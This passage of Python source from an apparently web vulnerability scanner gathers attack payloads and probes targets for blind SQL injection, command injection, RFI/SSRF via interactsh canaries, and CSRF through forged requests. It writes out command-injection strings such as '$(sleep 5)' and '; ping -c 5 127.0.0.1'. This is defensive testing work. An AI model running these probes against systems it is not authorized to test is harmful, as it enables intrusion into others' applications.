                    # → fallback generico cross-WAF (#61).
                    vp = generic_waf_payloads(vuln_type, limit=12)
                    src = f"generic/{waf_vendor}"
                if vp:
                    all_payloads.extend(vp)
                    if self.verbose:
                        print(f"      🧬 +{len(vp)} payload anti-WAF ({src}) per {vuln_type}")
            except Exception as e:
                logger.debug(f"vendor payloads non caricati: {e}")

        # === Source 1: Native PayloadDB (highest priority - smart payloads) ===
        if PayloadDB is not None:
            native_payloads = []
            if vuln_type == 'sqli':
                native_payloads.extend(PayloadDB.SQLI_ERROR_BASED[:max_per_source])
                native_payloads.extend(PayloadDB.SQLI_UNION_BASED[:5])
            elif vuln_type == 'xss':
                native_payloads.extend(PayloadDB.XSS_BASIC[:max_per_source])
                native_payloads.extend(PayloadDB.XSS_FILTER_BYPASS[:5])
            elif vuln_type == 'rce':
                native_payloads.extend(getattr(PayloadDB, 'RCE_PAYLOADS', [])[:max_per_source])
            elif vuln_type == 'lfi':
                native_payloads.extend(getattr(PayloadDB, 'LFI_PAYLOADS', [])[:max_per_source])
            elif vuln_type == 'csrf':
                # CSRF testing: tentativo di eseguire azione senza token valido
                native_payloads = [
                    '',
                    ' ',
                    'invalid_token_12345',
                    'AAAAAAAAAAAAAAAA',
                    'stolen_token_xyz',
                ]
            elif vuln_type == 'xxe':
                native_payloads.extend(getattr(PayloadDB, 'XXE_PAYLOADS', [])[:max_per_source])
            elif vuln_type == 'crlf':
                native_payloads.extend(getattr(PayloadDB, 'CRLF_PAYLOADS', [])[:max_per_source])
            elif vuln_type == 'ssti':
                native_payloads.extend(getattr(PayloadDB, 'SSTI_PAYLOADS', [])[:max_per_source])
            elif vuln_type == 'xpath':
                native_payloads.extend(getattr(PayloadDB, 'XPATH_PAYLOADS', [])[:max_per_source])

            all_payloads.extend(native_payloads)

        # === Source 1.5: pack traversal LFI (F5-B), vendor-agnostico ===
        if vuln_type == 'lfi':
            try:
                from core.fusion.payload_packs import traversal_payloads
                all_payloads.extend(traversal_payloads(limit=80))
            except Exception as e:
                logger.debug(f"pack traversal non caricato: {e}")

        # === Source 2: External wordlists (ENHANCED) ===
        technology = self._detect_technology_from_endpoint(endpoint) if endpoint else None

        wordlists = self.wordlist_mapper.get_wordlists_for_vulnerability(
            vuln_type, technology=technology
        )

        if self.verbose and wordlists:
            print(f"      📚 Found {len(wordlists)} wordlist files for {vuln_type}" +
                  (f" (tech: {technology})" if technology else ""))

        # Use intelligent loader if available, otherwise old per-file reading
        if self.wordlist_mapper.use_intelligent_scan and wordlists:
            wordlist_paths = [wl['path'] for wl in wordlists]
            wordlist_payloads = self.wordlist_mapper.load_payloads_from_files(
                wordlist_paths,
                max_payloads=150
            )
            all_payloads.extend(wordlist_payloads)
        else:
            for wordlist in wordlists[:3]:
                if not os.path.exists(wordlist['path']):
                    continue
                try:
                    with open(wordlist['path'], 'r', encoding='utf-8', errors='ignore') as f:
                        count = 0
                        for line in itertools.islice(f, max_per_source * 10):
                            line = line.strip()
                            if not line or line.startswith('#'):
                                continue
                            line = self._substitute_wordlist_placeholders(line)
                            if self._is_valid_payload(line):
                                all_payloads.append(line)
                                count += 1
                                if count >= max_per_source:
                                    break
                except Exception as e:
                    logger.error(f"Error reading wordlist {wordlist['path']}: {e}")

        # === Source 3: Internal fallback (if nothing else available) ===
        if not all_payloads:
            internal_payloads = self.wordlist_mapper.get_internal_payloads(vuln_type)
            if internal_payloads:
                all_payloads.extend(internal_payloads[:max_per_source * 2])

        # Deduplicate preserving order (native payloads first)
        seen = set()
        unique_payloads = []
        for p in all_payloads:
            if p not in seen:
                seen.add(p)
                unique_payloads.append(p)

        return unique_payloads

    def _detect_technology_from_endpoint(self, endpoint):
        """
        Detect technology stack from endpoint for technology-specific payloads.

        Returns:
            Technology string (mysql, php, etc.) or None
        """
        if not endpoint:
            return None

        url = endpoint.get('url', '').lower()

        # Check detected tech (se disponibile)
        if hasattr(self, 'detected_tech') and self.detected_tech:
            tech = str(self.detected_tech).lower()
            if 'mysql' in tech or 'mariadb' in tech:
                return 'mysql'
            if 'postgresql' in tech or 'postgres' in tech:
                return 'postgresql'
            if 'mssql' in tech or 'sqlserver' in tech:
                return 'mssql'
            if 'oracle' in tech:
                return 'oracle'

        # Fallback: euristica da URL
        if '.php' in url or 'php' in url:
            return 'php'
        if '.asp' in url or 'aspx' in url:
            return 'asp'
        if '.jsp' in url or 'java' in url:
            return 'java'

        return None

    def _test_timing_sqli(self, endpoint, param):
        """
        Test for time-based blind SQL injection.

        Sends SLEEP/WAITFOR payloads and measures response time.
        Verifies by sending a non-delayed version to confirm the delay was caused by the payload.

        Returns:
            True if time-based SQLi confirmed, False otherwise
        """
        if PayloadDB is None:
            return False

        url = endpoint['url']
        param_name = param['name']
        # Threshold dinamico da SQLite (TASK 4.3) — in secondi
        # Key: crawler.timing.sqli_sleep.{hash} — corrisponde a threshold_id in record e prior
        time_threshold = self.learning_db.get_prior(
            f'crawler.timing.sqli_sleep.{_hash_target(url)}',
            static_fallback=4000.0
        ) / 1000.0 if self.learning_db else 4.0

        if self.verbose:
            print(f"    Testing time-based blind SQLi...")

        for payload in PayloadDB.SQLI_TIME_BASED[:5]:
            # Issue #75: honor Ctrl+C in the per-payload loop. Timing SQLi
            # can send up to 5 payloads, each with a long sleep → the whole
            # pass can take 30s+ and makes the skip feel unresponsive.
            if getattr(self, '_skip_current_test', False):
                return False
            try:
                self.rate_limiter.wait()

                # Send delayed payload
                start_time = time.time()
                response = self._send_raw_payload(endpoint, param, payload)
                elapsed = time.time() - start_time

                if response is None:
                    continue

                if self.verbose:
                    print(f"      Timing test: '{payload[:40]}...' -> {elapsed:.2f}s")

                if elapsed >= time_threshold:
                    # Verify: send non-delayed version
                    verify_payload = payload.replace('5', '0').replace("'0:0:5'", "'0:0:0'")
                    self.rate_limiter.wait()
                    start_verify = time.time()
                    self._send_raw_payload(endpoint, param, verify_payload)
                    verify_elapsed = time.time() - start_verify

                    # Bound the raw delta against the sleep duration actually
                    # requested in the payload. Without this, a slow error
                    # path (vidaxl FP: SLEEP(5) → 1.4s on four probes and
                    # 8.99s on a fifth with csrf_token=…) still trips the
                    # threshold*0.8 heuristic. The RCE-side helper
                    # _time_based_confirms gives the same verdict shape.
                    requested_delay = _parse_sqli_sleep_duration(payload)
                    if requested_delay is not None:
                        delta = elapsed - verify_elapsed
                        bound_ok, bound_reason = _time_based_confirms(
                            requested_delay, delta
                        )
                        if not bound_ok:
                            if self.verbose:
                                print(f"      ↓ SQLi time-based denied: {bound_reason}")
                            continue

                    if elapsed - verify_elapsed >= time_threshold * 0.8:
                        confidence = 90
                        if self.verbose:
                            print(f"    CONFIRMED time-based SQLi (delay: {elapsed:.1f}s)")

                        # Record timing observation for adaptive learning (TASK 5.2)
                        if self.learning_db and self.scan_id is not None:
                            try:
                                self.learning_db.record_timing_threshold(
                                    scan_id=self.scan_id,
                                    threshold_id='sqli_sleep',
                                    tool='crawler',
                                    target=url,
                                    baseline_ms=verify_elapsed * 1000,
                                    triggered_ms=elapsed * 1000,
                                    confirmed=True,
                                )
                            except Exception:
                                pass

                        # Issues #97 + #98: pass confirmed status, time-based
                        # context, timing-delta evidence and HTTP metadata so
                        # the JSON record is honest; type must be lowercase.
                        self.vuln_logger.log_vulnerability(
                            endpoint=url,
                            parameter=param_name,
                            payload=payload,
                            vulnerability_type='sqli',
                            confidence=confidence,
                            response_status=response.status_code,
                            response_length=len(response.content),
                            context='time-based',
                            evidence=(f"timing delta: {elapsed:.2f}s vs "
                                      f"baseline {verify_elapsed:.2f}s "
                                      f"(threshold >= {time_threshold:.1f}s)"),
                            verification_status_override='confirmed',
                            param_location=param.get('location'),
                            path_index=param.get('path_index'),
                        )

                        self.results['vulnerability_test_results'].append({
                            'endpoint': url,
                            'parameter': param_name,
                            'vulnerability_type': 'sqli',
                            'payload': payload,
                            'technique': 'time_based',
                            'bypass_used': None,
                            'response_status': response.status_code,
                            'response_length': len(response.content),
                            'timestamp': time.strftime('%H:%M:%S'),
                            'confidence': confidence
                        })
                        self.performance_monitor.increment_vulnerabilities()
                        return True

            except Exception as e:
                logger.debug(f"Time-based test error: {e}")

        return False

    def _test_boolean_sqli(self, endpoint, param):
        """
        Test for boolean-based blind SQL injection.

        Sends TRUE/FALSE condition pairs and compares responses.
        If TRUE response matches baseline but FALSE differs significantly -> SQLi.

        Returns:
            True if boolean-based SQLi confirmed, False otherwise
        """
        if PayloadDB is None:
            return False

        url = endpoint['url']
        param_name = param['name']

        if self.verbose:
            print(f"    Testing boolean-based blind SQLi...")

        try:
            # Get baseline response using actual parameter value (not hardcoded)
            # Priority: 1) param['value'], 2) param['value_sample'], 3) fallback to '1'
            baseline_value = effective_param_value(param, '1')

            if self.verbose:
                print(f"      Using baseline value: {baseline_value}")

            self.rate_limiter.wait()
            baseline = self._send_raw_payload(endpoint, param, baseline_value)
            if baseline is None:
                return False
            baseline_text = baseline.text[:5000] if baseline.text else ""
            baseline_size = len(baseline.content)

        except Exception:
            return False

        if self.verbose:
            print(f"      Baseline: value='{baseline_value}', size={len(baseline.content)}")

        similarity_threshold = 0.75

        for true_payload, false_payload in PayloadDB.SQLI_BOOLEAN_BASED[:5]:
            # Issue #75: honor Ctrl+C in the per-pair loop (5 pairs ×
            # 2 requests each = up to 10 round-trips).
            if getattr(self, '_skip_current_test', False):
                return False
            try:
                self.rate_limiter.wait()
                true_resp = self._send_raw_payload(endpoint, param, true_payload)
                self.rate_limiter.wait()
                false_resp = self._send_raw_payload(endpoint, param, false_payload)

                if true_resp is None or false_resp is None:
                    continue

                if self.verbose:
                    print(f"      Testing: TRUE='{true_payload[:30]}...' vs FALSE='{false_payload[:30]}...'")

                true_text = true_resp.text[:5000] if true_resp.text else ""
                false_text = false_resp.text[:5000] if false_resp.text else ""

                # Calculate similarity ratios using semantic differ
                # (ignores CSRF tokens, session IDs, timestamps that change between requests)
                true_sim = SemanticResponseDiffer.similarity(baseline_text, true_text)
                false_sim = SemanticResponseDiffer.similarity(baseline_text, false_text)
                true_false_sim = SemanticResponseDiffer.similarity(true_text, false_text)

                true_size = len(true_resp.content)
                false_size = len(false_resp.content)
                # baseline_size already computed above from initial baseline request
                size_differential = abs(true_size - false_size)
                true_vs_baseline = abs(true_size - baseline_size)

                if self.verbose:
                    print(f"      TRUE={true_payload[:30]}... → size={true_size}")
                    print(f"      FALSE={false_payload[:30]}... → size={false_size}")
                    print(f"      Differential: {size_differential}, baseline_diff: {true_vs_baseline}")
                    print(f"        Similarity: true={true_sim:.2f}, false={false_sim:.2f}, diff={true_false_sim:.2f}")
                    print(f"        Size: baseline={baseline_size}, true={true_size}, false={false_size}, diff={size_differential}")

                # Primary condition: similarity
                similarity_match = (
                    true_sim > similarity_threshold and
                    false_sim < similarity_threshold and
                    true_false_sim < similarity_threshold
                )
                # Fallback: size differential
                # true close to baseline, false significantly different
                size_match = (
                    size_differential > 50 and
                    true_vs_baseline < size_differential and
                    true_vs_baseline < 200
                )

                if similarity_match or size_match:

                    confidence = 85
                    if self.verbose:
                        print(f"    CONFIRMED boolean-based SQLi (similarity: {true_false_sim:.2f})")

                    combined_payload = f"TRUE: {true_payload} / FALSE: {false_payload}"
                    # Issues #97 + #98: confirmed status + boolean-based context
                    # + similarity-based evidence + HTTP metadata; lowercase type.
                    self.vuln_logger.log_vulnerability(
                        endpoint=url,
                        parameter=param_name,
                        payload=combined_payload,
                        vulnerability_type='sqli',
                        confidence=confidence,
                        response_status=true_resp.status_code,
                        response_length=len(true_resp.content),
                        context='boolean-based',
                        evidence=(f"TRUE/FALSE response similarity "
                                  f"{true_false_sim:.2f} (below diverge threshold)"),
                        verification_status_override='confirmed',
                        param_location=param.get('location'),
                        path_index=param.get('path_index'),
                    )

                    self.results['vulnerability_test_results'].append({
                        'endpoint': url,
                        'parameter': param_name,
                        'vulnerability_type': 'sqli',
                        'payload': combined_payload,
                        'technique': 'boolean_based',
                        'bypass_used': None,
                        'response_status': true_resp.status_code,
                        'response_length': len(true_resp.content),
                        'timestamp': time.strftime('%H:%M:%S'),
                        'confidence': confidence
                    })
                    self.performance_monitor.increment_vulnerabilities()
                    return True

            except Exception as e:
                logger.debug(f"Boolean-based test error: {e}")

        return False

    def _test_timing_rce(self, endpoint, param):
        """
        Test for time-based blind Command Injection / RCE.

        Sends sleep/ping delay payloads and measures response time.
        Verifies with non-delayed version to confirm causality.

        Returns:
            True if time-based RCE confirmed, False otherwise
        """
        url = endpoint['url']
        param_name = param['name']
        # Threshold dinamico da SQLite (TASK 4.3) — in secondi
        # Key: crawler.timing.rce_sleep.{hash} — corrisponde a threshold_id in record e prior
        time_threshold = self.learning_db.get_prior(
            f'crawler.timing.rce_sleep.{_hash_target(url)}',
            static_fallback=4000.0
        ) / 1000.0 if self.learning_db else 4.0

        if self.verbose:
            print(f"    Testing time-based blind RCE...")

        timing_payloads = [
            ('; sleep 5', '; sleep 0'),
            ('| sleep 5', '| sleep 0'),
            ('& sleep 5', '& sleep 0'),
            ('`sleep 5`', '`sleep 0`'),
            ('$(sleep 5)', '$(sleep 0)'),
            ('; ping -c 5 127.0.0.1', '; echo ok'),
            ('| ping -c 5 127.0.0.1', '| echo ok'),
        ]

        for delay_payload, verify_payload in timing_payloads:
            # Issue #75: honor Ctrl+C in the per-payload loop (7 payloads ×
            # 5s sleep + 1 verify = up to 70s worst case).
            if getattr(self, '_skip_current_test', False):
                return False
            try:
                self.rate_limiter.wait()

                # Send delayed payload
                start_time = time.time()
                response = self._send_raw_payload(endpoint, param, delay_payload)
                elapsed = time.time() - start_time

                if response is None:
                    continue

                if elapsed >= time_threshold:
                    # Verify: send non-delayed version
                    self.rate_limiter.wait()
                    start_verify = time.time()
                    verify_resp = self._send_raw_payload(endpoint, param, verify_payload)
                    verify_elapsed = time.time() - start_verify

                    if verify_resp and elapsed - verify_elapsed >= time_threshold * 0.7:
                        confidence = 90

                        if self.verbose:
                            print(f"    CONFIRMED time-based RCE: {elapsed:.2f}s vs {verify_elapsed:.2f}s")

                        # Record timing observation for adaptive learning (TASK 5.2)
                        if self.learning_db and self.scan_id is not None:
                            try:
                                self.learning_db.record_timing_threshold(
                                    scan_id=self.scan_id,
                                    threshold_id='rce_sleep',
                                    tool='crawler',
                                    target=url,
                                    baseline_ms=verify_elapsed * 1000,
                                    triggered_ms=elapsed * 1000,
                                    confirmed=True,
                                )
                            except Exception:
                                pass

                        # Issues #97 + #98: confirmed status + time-based
                        # context + timing-delta evidence + HTTP metadata.
                        self.vuln_logger.log_vulnerability(
                            endpoint=url,
                            parameter=param_name,
                            payload=delay_payload,
                            vulnerability_type='rce',
                            confidence=confidence,
                            response_status=response.status_code,
                            response_length=len(response.content),
                            context='time-based',
                            evidence=(f"timing delta: {elapsed:.2f}s vs "
                                      f"baseline {verify_elapsed:.2f}s"),
                            verification_status_override='confirmed',
                            param_location=param.get('location'),
                            path_index=param.get('path_index'),
                        )

                        self.results['vulnerability_test_results'].append({
                            'endpoint': url,
                            'parameter': param_name,
                            'vulnerability_type': 'rce',
                            'payload': delay_payload,
                            'technique': 'time_based',
                            'bypass_used': None,
                            'response_status': response.status_code,
                            'response_length': len(response.content),
                            'timestamp': time.strftime('%H:%M:%S'),
                            'confidence': confidence
                        })
                        self.performance_monitor.increment_vulnerabilities()
                        return True

            except Exception as e:
                logger.debug(f"Time-based RCE test error: {e}")

        return False

    # ========== OUT-OF-BAND (interactsh) CONFIRMATION ==========

    def _start_oob_registration(self):
        """Kick off interactsh registration in a background thread at scan start
        so the first RFI/SSRF probe does not block on the ~15s handshake (M1).
        No-op when OOB is unavailable or already started."""
        provider = self.oob_provider
        if (provider is None or not getattr(provider, 'available', False)
                or self._oob_register_started or self._oob_domain is not None):
            return
        # OOB (interactsh) only confirms blind RFI/SSRF. If neither is enabled
        # (e.g. --xss), skip registration entirely — it is pure overhead.
        if not (self._vuln_type_enabled('rfi') or self._vuln_type_enabled('ssrf')):
            logger.debug("OOB registration skipped: rfi/ssrf not in scope")
            return
        self._oob_register_started = True

        def _register():
            try:
                domain = provider.register()
            except Exception as e:
                logger.debug(f"OOB register failed: {e}")
                domain = None
            self._oob_domain = domain or ''
            self._oob_registered.set()
            if domain:
                # debug-level: the startup "OOB" row already announces OOB; this
                # async registration completes mid-scan, so an info line here lands
                # in the middle of unrelated output (e.g. the seeding banner).
                logger.debug(f"OOB (interactsh) registered: {domain}")

        threading.Thread(target=_register, daemon=True, name='oob-register').start()

    def _ensure_oob(self):
        """Return the registered interactsh domain, or None when OOB is off.

        If background registration is in flight (started at scan start), wait a
        short bounded time for it rather than blocking the scan; a later probe
        will pick up the domain once ready. Falls back to a lazy synchronous
        register when no background registration was started (e.g. unit tests)."""
        if self._oob_domain is not None:
            return self._oob_domain or None
        provider = self.oob_provider
        if provider is None or not getattr(provider, 'available', False):
            self._oob_domain = ''
            return None
        if self._oob_register_started:
            self._oob_registered.wait(timeout=2.0)
            return self._oob_domain or None
        # Lazy synchronous fallback (no background registration started).
        try:
            domain = provider.register()
        except Exception as e:
            logger.debug(f"OOB register failed: {e}")
            domain = None
        self._oob_domain = domain or ''
        if domain:
            logger.debug(f"OOB (interactsh) registered: {domain}")
        return domain

    def _send_oob_probes(self, endpoint, param, vuln_type):
        """Inject a unique interactsh canary into the parameter for blind RFI/
        SSRF. Confirmation is out-of-band: if the server fetches the canary, the
        callback is correlated at the end of the scan (_finalize_oob).

        No-op when OOB is unavailable, so it is safe to call unconditionally."""
        domain = self._ensure_oob()
        if not domain:
            # M2: tell the user ONCE that a blind RFI/SSRF vector was found but
            # cannot be confirmed out-of-band because interactsh is missing.
            provider = self.oob_provider
            if (provider is None or not getattr(provider, 'available', False)) \
                    and not self._oob_unavailable_warned:
                self._oob_unavailable_warned = True
                logger.info(
                    "OOB unavailable (interactsh-client not found on PATH) — "
                    "blind RFI/SSRF cannot be confirmed out-of-band. Install "
                    "projectdiscovery/interactsh-client to enable it."
                )
            return
        token = secrets.token_hex(5)
        canary = f"{token}.{domain}"
        self._oob_canaries[token] = {
            'endpoint': endpoint.get('url'),
            'param': param.get('name'),
            'param_location': param.get('location'),
            'path_index': param.get('path_index'),
            'vuln_type': vuln_type,
        }
        if vuln_type == 'rfi':
            values = [f"http://{canary}/rfi", f"//{canary}/rfi"]
        else:  # ssrf (and other url-fetch vectors)
            values = [f"http://{canary}/ssrf"]
        for value in values:
            try:
                if self.rate_limiter:
                    self.rate_limiter.wait()
                self._send_raw_payload(endpoint, param, value)
            except Exception as e:
                logger.debug(f"OOB probe send error: {e}")

    @staticmethod
    def _oob_correlate(interactions, canaries):
        """Pure correlation: map each OOB interaction back to the canary token it
        hit. Returns [(context, interaction)] once per (token, protocol) so a
        param that triggered both a DNS and an HTTP callback is reported once per
        protocol, never duplicated. Unit-tested without the binary."""
        findings = []
        seen = set()
        for inter in interactions:
            full_id = (getattr(inter, 'full_id', '') or '').lower()
            protocol = getattr(inter, 'protocol', '') or ''
            for token, ctx in canaries.items():
                key = (token, protocol)
                if token.lower() in full_id and key not in seen:
                    seen.add(key)
                    findings.append((ctx, inter))
        return findings

    def _finalize_oob(self):
        """Poll interactsh for callbacks and log any confirmed blind RFI/SSRF.
        Called once post-scan, before the summary is generated."""
        provider = self.oob_provider
        if provider is None or not getattr(provider, 'available', False):
            return
        if not self._oob_canaries:
            try:
                provider.close()
            except Exception:
                pass
            return
        try:
            interactions = provider.poll(wait=3.0)
        except Exception as e:
            logger.debug(f"OOB poll failed: {e}")
            interactions = []

        for ctx, inter in self._oob_correlate(interactions, self._oob_canaries):
            logger.info(
                f"OOB callback ({inter.protocol}) from {inter.remote_address} "
                f"confirms {ctx['vuln_type'].upper()} on {ctx['endpoint']} ({ctx['param']})"
            )
            try:
                self.vuln_logger.log_vulnerability(
                    endpoint=ctx['endpoint'],
                    parameter=ctx['param'],
                    payload=f"http://<canary>.{self._oob_domain}/ ({inter.protocol} callback)",
                    vulnerability_type=ctx['vuln_type'],
                    response_status=200,
                    method='GET',
                    confidence=95,
                    param_location=ctx.get('param_location'),
                    path_index=ctx.get('path_index'),
                )
            except Exception as e:
                logger.debug(f"OOB finding log error: {e}")

        try:
            provider.close()
        except Exception:
            pass

    class _CSRFFindingAdapter:
        """Adapter so a CSRFFinding (no ``payload`` attribute) flows through
        :meth:`_record_context_finding`, which expects ``technique``/``payload``/
        ``confidence``/``evidence`` like the injection findings."""
        def __init__(self, finding):
            self.technique = finding.technique
            self.payload = f"forged request ({finding.technique.value})"
            self.confidence = finding.confidence
            self.evidence = finding.evidence

    def _register_csrf_candidate(self, endpoint):
        """Record a state-changing endpoint for the isolated CSRF final phase.

        Only POST/PUT/PATCH/DELETE qualify (a safe method re-rendering a page is
        not a forged action). Deduplicated by (url, method) and capped at
        ``_CSRF_MAX_ENDPOINTS`` so the extra forged traffic stays small."""
        try:
            method = (endpoint.get('method') or 'GET').upper()
            if method not in ('POST', 'PUT', 'PATCH', 'DELETE'):
                return
            url = endpoint.get('url')
            if not url:
                return
            key = (url, method)
            if key in self._csrf_candidate_keys:
                return
            if len(self._csrf_candidates) >= _CSRF_MAX_ENDPOINTS:
                return
            params = {}
            for p in endpoint.get('parameters', []) or []:
                name = p.get('name')
                if name:
                    params[name] = effective_param_value(p, 'test')
            self._csrf_candidate_keys.add(key)
            self._csrf_candidates.append({
                'url': url, 'method': method, 'params': params,
                'param': next(iter(params), '<form>'),
            })
        except Exception as e:
            logger.debug(f"csrf candidate register error: {e}")

    def _finalize_csrf(self):
        """Isolated post-scan CSRF confirmation.

        For each collected state-changing endpoint: establish that the action
        WORKS legitimately (full params incl. token, same origin), then replay
        it in attacker shape — token stripped and/or a cross-site Origin/Referer
        — reusing the scan session so the forged request rides the victim's
        ambient cookies; the attacker headers are per-request (not persisted) and
        this runs after every other test, so any Set-Cookie on the forged reply
        cannot perturb earlier work. Confirms only when the forged action still succeeds
        and is not rejected (see csrf_context.confirm_forgery). A stale/consumed
        token simply makes the legit baseline fail, in which case nothing is
        confirmed (conservative, never a false positive)."""
        if not CSRF_CONTEXT_AVAILABLE or not getattr(self, '_csrf_candidates', None):
            return
        tested = 0
        for cand in self._csrf_candidates[:_CSRF_MAX_ENDPOINTS]:
            url = cand['url']
            method = cand['method']
            params = cand['params']
            if method not in ('POST', 'PUT', 'PATCH', 'DELETE'):
                continue
            token_present = has_csrf_token(params)

            # A CSRF attacker rides the victim's ambient cookies (carried by the
            # session) but sends NO anti-CSRF token (stripped from the body) and
            # a foreign Origin/Referer (per-request headers, not persisted).
            # This runs last, so any Set-Cookie on the forged reply cannot
            # perturb an earlier test.
            last = {'resp': None}

            def _send(data, extra_headers=None):
                try:
                    if self.rate_limiter:
                        self.rate_limiter.wait()
                    r = self.session.request(
                        method, url, data=data, headers=extra_headers or {},
                        timeout=self.http_timeout, verify=_VERIFY_TLS,
                        allow_redirects=False,
                    )
                except Exception as e:
                    logger.debug(f"csrf forged send error: {e}")
                    return (None, None)
                last['resp'] = r
                return (r.status_code, r.text or '')

            def _legit():
                return _send(params)

            if token_present:
                forged_no_token = lambda: _send(strip_tokens(params))  # noqa: E731
                forged_no_token_xo = lambda: _send(strip_tokens(params),  # noqa: E731
                                                   cross_site_headers())
                forged_xo = None
            else:
                forged_no_token = None
                forged_no_token_xo = None
                forged_xo = lambda: _send(params, cross_site_headers())  # noqa: E731

            try:
                finding = probe_and_confirm_csrf(
                    _legit, forged_no_token, forged_no_token_xo, forged_xo,
                    token_present=token_present,
                )
            except Exception as e:
                logger.debug(f"csrf confirm error for {url}: {e}")
                finding = None
            tested += 1

            if finding is not None:
                resp = last['resp']
                adapter = SmartCrawler._CSRFFindingAdapter(finding)
                try:
                    self._record_context_finding(
                        'csrf', {'url': url, 'method': method},
                        {'name': cand.get('param', '<form>')}, adapter, resp,
                    )
                except Exception as e:
                    logger.debug(f"csrf record error: {e}")

        if self.verbose and tested:
            print(f"  🔒 CSRF final phase: forged {tested} state-changing endpoint(s)")

    def _send_raw_payload(self, endpoint, param, payload):
        """
        Send a single payload and return the raw response.
        Used by timing/boolean techniques that need direct response access.

        Returns:
            requests.Response or None on error
        """
        try:
            base_url = endpoint['url']
            param_name = param['name']
            method = endpoint.get('method', 'GET')

            # Circuit breaker check
            if self._is_circuit_broken(base_url, param_name):
                return None

            # Path-segment injection (PR #174): same rewrite rule as
            # test_single_payload. Without this mirror the baseline and
            # raw-payload probes would still query-inject while the main
            # test path rewrites the segment — the two paths would hit
            # different URL shapes and the verifier's baseline comparison
            # would be meaningless.
            param_location = param.get('location', 'query')
            path_index = param.get('path_index')
            if method.upper() == 'GET' and param_location == 'path':
                if path_index is None:
                    return None
                test_url = self._build_path_segment_url(
                    base_url, path_index, payload, endpoint, param_name
                )
                if test_url is None:
                    return None
                resp = self.session.get(test_url, timeout=self.http_timeout, verify=False, allow_redirects=True)
            elif method.upper() == 'GET':
                separator = '&' if '?' in base_url else '?'
                test_url = f"{base_url}{separator}{param_name}={urllib.parse.quote(payload)}"
                # Add other form parameters (e.g. Submit=Submit)
                for p in endpoint.get('parameters', []):
                    p_name = p.get('name', '')
                    if p_name and p_name != param_name:
                        p_value = effective_param_value(p, '')
                        test_url += f"&{urllib.parse.quote(p_name)}={urllib.parse.quote(p_value)}"
                resp = self.session.get(test_url, timeout=self.http_timeout, verify=False, allow_redirects=True)
            elif param_location == 'path':
                # Path segment on a POST endpoint — no sensible shape. Skip.
                return None
            else:
                post_data = {param_name: payload}
                for p in endpoint.get('parameters', []):
                    p_name = p.get('name', '')
                    if p_name and p_name != param_name:
                        post_data[p_name] = effective_param_value(p, '')
                resp = self.session.post(base_url, data=post_data, timeout=self.http_timeout, verify=False, allow_redirects=True)

            # Detect WAF block vs real session loss
            if resp and resp.url:
                final_url_lower = resp.url.lower()
                if final_url_lower != base_url.lower():
                    # PHPIDS/WAF redirect - payload blocked but session is valid
                    if 'phpids=' in final_url_lower or 'waf' in final_url_lower:
                        logger.debug(f"WAF/IDS blocked raw payload: {resp.url}")
                        return None

                    # Redirect to login — distinguish session loss from payload-induced redirect
                    login_indicators = ['login.php', 'signin', '/auth']
                    if any(ind in final_url_lower for ind in login_indicators):
                        auth_configured = bool(
                            self.auth_manager and self.auth_manager.auth_config
                        )
                        if not auth_configured:
                            logger.debug(
                                f"App redirect to login (no auth configured, payload-induced): {resp.url}"
                            )
                            return resp
                        logger.warning(f"Session lost in raw payload: redirected to {resp.url}")
                        self._try_reauth()
                        return None

            return resp

        except Exception as e:
            logger.debug(f"Raw payload send error: {e}")
            return None

    def _sync_native_detector_cookies(self):
        """Sync session cookies with native detector for authenticated testing"""
        if not self.native_detector:
            return

        try:
            if hasattr(self.session, 'cookies') and self.session.cookies:
                cookies_dict = dict(self.session.cookies)
                if cookies_dict:
                    self.native_detector.session.cookies.update(cookies_dict)
                    if self.verbose:
                        print(f"  🔄 Synced {len(cookies_dict)} cookies with native detector")
        except Exception as e:
            logger.warning(f"Failed to sync native detector session: {e}")

    def _try_reauth(self):
        """
        Try to re-authenticate when session is lost.
        Returns True if re-authentication succeeded.
        """
        if not hasattr(self, '_reauth_lock'):
            self._reauth_lock = False
            self._reauth_count = 0

        # Prevent concurrent re-auth attempts and limit total retries
        if self._reauth_lock or self._reauth_count >= 5:
            return False

        self._reauth_lock = True
        try:
            if (self.auth_manager and self.auth_manager.auth_config):
                logger.info("Attempting session re-authentication...")
                result = self.auth_manager.setup_authentication(
                    self.session, self.auth_manager.auth_config
                )
                if result:
                    self._reauth_count += 1
                    self._sync_native_detector_cookies()
                    logger.info("Session re-authenticated successfully")
                    if self.verbose:
                        print(f"      🔄 Session re-authenticated (attempt {self._reauth_count}/5)")
                    return True
                else:
                    logger.warning("Re-authentication failed")
            return False
        except Exception as e:
            logger.error(f"Re-authentication error: {e}")
            return False
        finally:
            self._reauth_lock = False

    def test_with_wordlists(self, endpoint, param, vuln_type, wordlists):
        """
        Test vulnerability using wordlists and bypasses con lazy loading.

        Migliorie:
        - Lazy loading con itertools.islice (no caricamento file interi)
        - Payload validation per skippare payload invalidi
        - Rate limiting integrato
        - Performance monitoring
        - ⚠️ FALLBACK a payload interni se wordlist esterni non disponibili
        """
        tested_payloads = set()  # Per evitare duplicati
        max_payloads_per_list = 10  # Limit for immediate testing

        # Collect payloads con LAZY LOADING da file esterni
        all_payloads = []
        external_loaded = False

        for wordlist in wordlists[:3]:  # Limit to first 3 wordlists
            if not os.path.exists(wordlist['path']):
                continue

            try:
                with open(wordlist['path'], 'r', encoding='utf-8', errors='ignore') as f:
                    # ⚡ LAZY LOADING: leggi solo i payload necessari, non tutto il file
                    payload_count = 0
                    for line in itertools.islice(f, max_payloads_per_list * 10):  # Max 100 lines per file
                        line = line.strip()
                        # Skippa commenti e righe vuote
                        if not line or line.startswith('#'):
                            continue

                        line = self._substitute_wordlist_placeholders(line)

                        # ✅ PAYLOAD VALIDATION
                        if self._is_valid_payload(line):
                            all_payloads.append(line)
                            payload_count += 1
                            if payload_count >= max_payloads_per_list:
                                break

                if payload_count > 0:
                    external_loaded = True
                    if self.verbose:
                        print(f"    📚 Loaded {payload_count} payloads from: {wordlist['source']}/{wordlist['relative_path']}")

            except IOError as e:
                logger.error(f"IO error reading wordlist {wordlist['path']}: {e}")
                self.performance_monitor.increment_errors()
            except Exception as e:
                logger.error(f"Unexpected error reading wordlist {wordlist['path']}: {e}", exc_info=True)
                self.performance_monitor.increment_errors()
                continue

        # ⚠️ FALLBACK: se nessun wordlist esterno disponibile, usa payload interni
        if not all_payloads:
            internal_payloads = self.wordlist_mapper.get_internal_payloads(vuln_type)
            if internal_payloads:
                all_payloads = internal_payloads[:max_payloads_per_list * 2]
                if self.verbose:
